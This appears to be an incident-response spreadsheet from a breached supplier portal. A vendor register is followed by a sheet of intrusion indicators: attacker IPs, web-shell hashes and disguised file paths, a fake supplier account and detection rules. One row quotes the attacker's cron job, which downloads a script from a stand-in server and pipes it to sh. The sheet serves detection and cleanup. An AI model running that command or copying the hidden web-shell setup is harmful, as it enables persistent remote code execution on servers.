| 10050 | Crystal Hightower dba Sandhill Trucking | GA | ACH only | SSN | 6742 | W-9 is in List B. |   |   |   |
| 10054 | Grand Bay Timber Inc | GA | W-9 only | EIN | 6025 | ACH form is in List B. |   |   |   |
| 10055 | Gaskins Forestry Services LLC | GA | ACH only | EIN | 6317 | W-9 is in List B. |   |   |   |
| 10060 | Cane Mill Logging Inc | GA | ACH only | EIN | 6263 | W-9 is in List B. |   |   |   |
| 10063 | Connell Logging Inc | AL | W-9 only | EIN | 6099 | ACH form is in List B. |   |   |   |
| 10064 | Connell Site Prep LLC | FL | ACH only | SSN | 6041 | W-9 is in List B. |   |   |   |
| 10069 | Swamp Fox Timber LLC | SC | W-9 only | SSN | 6648 | ACH form is in List B. |   |   |   |
| 10072 | Mathis Family Trust | GA | ACH only | EIN | 6558 | W-9 is in List B. |   |   |   |
| 10077 | Vickers Family Trust | AL | W-9 only | SSN | 5874 | ACH form is in List B. |   |   |   |
| 10091 | Selph Transport LLC | GA | W-9 only | EIN | 5966 | ACH form is in List B. |   |   |   |
| 10100 | Clinton J. Cribb | GA | W-9 only | SSN | 5968 | ACH form is in List B. |   |   |   |
| 10102 | Alvin W. Paulk | GA | ACH only | SSN | 6779 | W-9 is in List B. |   |   |   |
| 10104 | Lamar Carver dba Gum Branch Timber Harvesting | GA | ACH only | EIN | 6153 | W-9 is in List B. |   |   |   |
| 10114 | Hurst Logging LLC | GA | ACH only | SSN | 6587 | W-9 is in List B. |   |   |   |
| 10118 | Emmett M. Cowart | FL | ACH only | SSN | 6588 | W-9 is in List B. |   |   |   |
| 10132 | J&amp;C Transport LLC | FL | ACH only | EIN | 5875 | W-9 is in List B. |   |   |   |
| 10134 | Boatright &amp; Sons Trucking LLC | GA | W-9 only | EIN | 6333 | ACH form is in List B. |   |   |   |
| 10135 | S&amp;R Trucking LLC | GA | ACH only | EIN | 6066 | W-9 is in List B. |   |   |   |
| 10151 | Clifford J. Corbitt | FL | ACH only | SSN | 6695 | W-9 is in List B. |   |   |   |
| 10163 | Donnie Lastinger dba Lastinger Chipping | GA | W-9 only | EIN | 6804 | ACH form is in List B. |   |   |   |
| 10166 | Chitty Timberlands LLC | GA | ACH only | EIN | 5876 | W-9 is in List B. |   |   |   |
| 10168 | Roberson Farms LLC | FL | W-9 only | EIN | 5920 | ACH form is in List B. |   |   |   |
| 10170 | Blanton Site Prep LLC | GA | ACH only | EIN | 6421 | W-9 is in List B. |   |   |   |
| 10181 | Cecil E. Tucker | FL | ACH only | SSN | 6162 | W-9 is in List B. |   |   |   |
| 10185 | Palmetto Hauling Inc | GA | ACH only | EIN | 5895 | W-9 is in List B. |   |   |   |
| 10219 | Roundtree Timber LLC | GA | ACH only | EIN | 6358 | W-9 is in List B. |   |   |   |
| 10220 | J&amp;T Timber LLC | GA | ACH only | EIN | 6800 | W-9 is in List B. |   |   |   |
| 10227 | Warren Farms LLC | GA | ACH only | EIN | 6159 | W-9 is in List B. |   |   |   |
| 10229 | Flatwoods Timber Inc | FL | ACH only | EIN | 6259 | W-9 is in List B. |   |   |   |
| 10233 | Guthrie &amp; Sons Logging LLC | FL | ACH only | EIN | 5858 | W-9 is in List B. |   |   |   |

… (653 more rows in the original file)

**Sheet: Indicators**

| Indicators to block and search on |   |   |   |   |
|---|---|---|---|---|
| The program was used from at least two addresses, so a block on them will not keep this intruder out. Search as far back as your logs go: the upload hole has been open since 6 November 2025. |   |   |   |   |
| Type | Indicator | What it is | What to do | Source |
| Address | 203.0.113.77 | 8 Apr 22:41 to 23:11. Registered, uploaded the program, set it up. | BLOCK and search | suppliers\_access.log |
| Address | 198.51.100.23 | 10 Apr 01:31 to 01:55 and 12 Apr 02:47 to 02:49. Both downloads. | BLOCK and search | suppliers\_access.log |
| Address | 192.0.2.214 | Intruder's own server. web01 tried it 106 times on 443 and 8080, all refused. No inbound visits from it. | BLOCK and search all hosts, both directions | fw\_web01\_sessions.csv |
| Web address | https://192.0.2.214/s/w1 | Script the hourly job tried to fetch. | Search proxy and firewall logs | web01\_audit.log |
| SHA-256 | e42a6be76c5bcef6a0f402fba2579890918a526cbc03303f3069cbca764b7cdb | The intruder's program (web shell), 244 bytes. Three copies on web01, listed below. | Search all servers | web01\_filelist.csv |
| SHA-256 | e788103ee15318fcd2af9b73b4ebbb33a903b020de7b307d71f5fed0f433e548 | d2.tgz, the Sunday package. A copy anywhere but web01 or the evidence share would mean it left. | Search all servers | web01\_filelist.csv |
| SHA-256 | e6783680dd245d5a4342f7bf4b1e85bc6a01a165a3faca099caac9f0149b067f | www-data crontab with the hourly job. | Search web servers | web01\_filelist.csv |
| SHA-256 | 35b35e57752149fd99e5d7191cf4a0d19ad1041a6085d919e658782b46d06860 | The intruder's first PDF, uploaded as an insurance certificate. Not examined. | Search; do not open | web01\_filelist.csv |
| File | /var/www/portal/assets/js/vendor/jquery.compat.phtml | Live copy of the program. Back-dated to 28 Aug 2023. | Remove with the rebuild | web01\_filelist.csv |
| File | /var/www/portal/uploads/2026/04/10629\_w9\_1775703201.phtml | SECOND live copy, the original upload. Not in the collection notes. | Remove with the rebuild; do not restore | web01\_filelist.csv |
| File | /var/www/portal/uploads/2026/04/10629\_w9\_1775703058.jpg | Same program stored as .jpg. Does not run under that name. | Do not restore | web01\_filelist.csv |
| File | /var/www/portal/uploads/2026/04/10629\_coi\_1775702793.pdf | The intruder's first PDF. | Do not restore | web01\_filelist.csv |
| File | /var/www/portal/assets/img/hero\_old.map | Login table, staged for download. Deleted by the intruder. | Search web logs and disk image | web01\_audit.log |
| File | /var/www/portal/assets/img/hero\_old.dat | W-9 and ACH package, staged for download. Deleted by the intruder. | Search web logs and disk image | web01\_audit.log |
| File | /tmp/.cache-7f/  (u.sql, d1.tgz, d2.tgz) | Working folder. Inside Apache's private /tmp on web01. Only d2.tgz remains. | Search all Linux servers | web01\_audit.log |
| File | /var/spool/cron/crontabs/www-data | Not ours. The portal's jobs are in /etc/cron.d/portal. | Remove with the rebuild | web01\_filelist.csv |
| Scheduled job | 41 \* \* \* \* curl -fsSk -m 10 https://192.0.2.214/s/w1 \| sh | The only line in that crontab. | Search all Linux crontabs | web01\_audit.log |
| Web request | POST to any path ending .phtml or .phar | The portal has no pages with these endings. Any reply of 200 is a hit. | Alert | suppliers\_access.log |
| Web request | Cookie named \_jqv | Key to the program. Not recorded in our log format; visible to anything that inspects web traffic. | Alert where traffic is inspected | jquery.compat.phtml.txt |
| SHA-256 of a value | 6b1f0c9e27d84a53be90a1f7c2d5e8463fa07b9d1c64e2850f9ab37d16c8e4f2 | Hash of the secret cookie value, from inside the program. Not a file hash. | Reference only | jquery.compat.phtml.txt |
| Browser string | python-requests/2.31.0 | On all 29 of the intruder's scripted requests and nobody else's here. A common tool, so weak on its own. | Search; do not block | suppliers\_access.log |
| Browser string | Mozilla/5.0 (X11; Linux x86\_64; rv:140.0) Gecko/20100101 Firefox/140.0 | On the intruder's 23 browser requests and nobody else's here. An ordinary browser. | Search; do not block | suppliers\_access.log |
| Portal account | 10629, Pine Level Hauling LLC, Jasper FL | Made by the intruder. Documents 6845, 6846, 6847. Its email address is in portal\_users and was not in the export. | Disable. Do not approve or pay. Search mail for its email address. | portal\_supplier\_register.xlsx |
| Database login | portal\_app on db02 (10.40.5.30) | Password read by the intruder 8 Apr 22:56. | Change now. Search db02 for logins from any host but 172.20.10.21. | web01\_audit.log |
| Checked and ruled out |   |   |   |   |
| Type | Indicator | What it is | What to do | Source |
| Address | 192.0.2.88 | 236 password guesses on 5 Apr, 03:14 to 03:25. All failed. No link to this intruder found. | Block if you wish | suppliers\_access.log |
| Address | 10.40.9.50 | Our vulnerability scanner, 2 Apr 20:00. Its probes include /uploads/shell.php; all got "not found". | Do not block | suppliers\_access.log |
| Address | 91.189.91.81 | Ubuntu updates. Daily, before and after the break-in. | Do not block | fw\_web01\_sessions.csv |
| Address | Internet scanners (zgrab, Censys, curl, python-requests/2.32.3) | Routine probing for files we do not have. All got "not found" or "refused". | No action. Block single addresses, not whole ranges | suppliers\_access.log |
| Login | Dylan Carter from 10.40.2.15, 7 Apr 10:12 | Admin login the day before. Checked for updates and Apache status. | No action | web01\_audit.log |
